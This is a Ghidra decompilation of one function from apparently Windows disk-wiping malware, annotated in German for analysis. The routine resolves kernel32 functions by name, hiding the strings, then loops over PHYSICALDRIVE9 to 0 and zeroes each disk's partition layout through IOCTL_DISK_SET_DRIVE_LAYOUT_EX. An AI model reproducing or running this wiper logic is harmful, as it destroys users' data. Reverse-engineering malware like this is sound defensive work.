/*
\\.\PHYSICALDRIVE9 erstellen
Handle öffnen und über IO Control ersten 1920 bytes des physischen Speichers auf 0 setzen. 

*/
void FUN_1920BytesPhysicalDriveÜberschreibenFÜr9Drives(void)

{
  code *CloseHandleFunction;
  int HandleZuPhysikalischemLaufwerk;
  bool LetzterDrive?;
  undefined4 BytesReturned;
  code *CreateFileWFunction;
  char CloseHandlestring [12];
  int Zahl9;
  undefined1 ArrayDasMitNullenInitialisiertWird [1924];
  code *DeviceIoControlFunction;
  char \\.\PHYSICALDRIVEmitnullen [36];
  char DeviceIocontrolString [16];
  char CreateFileWString [12];
  char kernel32dllstringmitnullen [26];
  
  DeviceIoControlFunction = (code *)0x0;
  CreateFileWFunction = (code *)0x0;
  builtin_strncpy(DeviceIocontrolString,"DeviceIoControl",0x10);
  kernel32dllstringmitnullen[0] = 'k';
  kernel32dllstringmitnullen[1] = '\0';
  kernel32dllstringmitnullen[2] = 'e';
  kernel32dllstringmitnullen[3] = '\0';
  kernel32dllstringmitnullen[4] = 'r';
  kernel32dllstringmitnullen[5] = '\0';
  kernel32dllstringmitnullen[6] = 'n';
  kernel32dllstringmitnullen[7] = '\0';
  kernel32dllstringmitnullen[8] = 'e';
  kernel32dllstringmitnullen[9] = '\0';
  kernel32dllstringmitnullen[10] = 'l';
  kernel32dllstringmitnullen[0xb] = '\0';
  kernel32dllstringmitnullen[0xc] = '3';
  kernel32dllstringmitnullen[0xd] = '\0';
  kernel32dllstringmitnullen[0xe] = '2';
  kernel32dllstringmitnullen[0xf] = '\0';
  kernel32dllstringmitnullen[0x10] = '.';
  kernel32dllstringmitnullen[0x11] = '\0';
  kernel32dllstringmitnullen[0x12] = 'd';
  kernel32dllstringmitnullen[0x13] = '\0';
  kernel32dllstringmitnullen[0x14] = 'l';
  kernel32dllstringmitnullen[0x15] = '\0';
  kernel32dllstringmitnullen[0x16] = 'l';
  kernel32dllstringmitnullen[0x17] = '\0';
  kernel32dllstringmitnullen[0x18] = '\0';
  kernel32dllstringmitnullen[0x19] = '\0';
  builtin_strncpy(CreateFileWString,"CreateFileW",0xc);
  //Funktion CreateFile
  CreateFileWFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllstringmitnullen,(byte *)CreateFileWString);
  
//Funktion DeviceIoControlString aus kernel32.dll holen  
DeviceIoControlFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllstringmitnullen,(byte *)DeviceIocontrolString);
  builtin_strncpy(CloseHandlestring,"CloseHandle",0xc);
  //CloseHandle Funktion aus kernel32.dll holen
  CloseHandleFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllstringmitnullen,(byte *)CloseHandlestring);
  Zahl9 = 9;
  BytesReturned = 0;
  FUN_InitializeSizeWithZeros((int)ArrayDasMitNullenInitialisiertWird,0x780);
  \\.\PHYSICALDRIVEmitnullen[0] = '\\';
  \\.\PHYSICALDRIVEmitnullen[1] = '\0';
  \\.\PHYSICALDRIVEmitnullen[2] = '\\';
  \\.\PHYSICALDRIVEmitnullen[3] = '\0';
  \\.\PHYSICALDRIVEmitnullen[4] = '.';
  \\.\PHYSICALDRIVEmitnullen[5] = '\0';
  \\.\PHYSICALDRIVEmitnullen[6] = '\\';
  \\.\PHYSICALDRIVEmitnullen[7] = '\0';
  \\.\PHYSICALDRIVEmitnullen[8] = 'P';
  \\.\PHYSICALDRIVEmitnullen[9] = '\0';
  \\.\PHYSICALDRIVEmitnullen[10] = 'H';
  \\.\PHYSICALDRIVEmitnullen[0xb] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0xc] = 'Y';
  \\.\PHYSICALDRIVEmitnullen[0xd] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0xe] = 'S';
  \\.\PHYSICALDRIVEmitnullen[0xf] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x10] = 'I';
  \\.\PHYSICALDRIVEmitnullen[0x11] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x12] = 'C';
  \\.\PHYSICALDRIVEmitnullen[0x13] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x14] = 'A';
  \\.\PHYSICALDRIVEmitnullen[0x15] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x16] = 'L';
  \\.\PHYSICALDRIVEmitnullen[0x17] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x18] = 'D';
  \\.\PHYSICALDRIVEmitnullen[0x19] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x1a] = 'R';
  \\.\PHYSICALDRIVEmitnullen[0x1b] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x1c] = 'I';
  \\.\PHYSICALDRIVEmitnullen[0x1d] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x1e] = 'V';
  \\.\PHYSICALDRIVEmitnullen[0x1f] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x20] = 'E';
  \\.\PHYSICALDRIVEmitnullen[0x21] = '\0';
  \\.\PHYSICALDRIVEmitnullen[0x22] = '9';
  \\.\PHYSICALDRIVEmitnullen[0x23] = '\0';
  do {
    HandleZuPhysikalischemLaufwerk =
         (*CreateFileWFunction)(\\.\PHYSICALDRIVEmitnullen,0xc0000000,3,0,3,0x80,0); //Handle zu phyischem Speicher öffnen
    if (HandleZuPhysikalischemLaufwerk != -1) {
      //Aufruf von IOCTL_DISK_SET_DRIVE_LAYOUT_EX (kann Partitionstabelle eines physischen Speichers setzen), mit der Größe 0x780 und einem Buffer der 0 enthält
      (*DeviceIoControlFunction)
                (HandleZuPhysikalischemLaufwerk,0x7c054,ArrayDasMitNullenInitialisiertWird,0x780,0,0
                 ,&BytesReturned,0); 
      (*CloseHandleFunction)(HandleZuPhysikalischemLaufwerk);
    }
    \\.\PHYSICALDRIVEmitnullen[0x22] = \\.\PHYSICALDRIVEmitnullen[0x22] + -1;
    LetzterDrive? = Zahl9 != 0;
    Zahl9 = Zahl9 + -1;
  } while (LetzterDrive?);
  return;
}

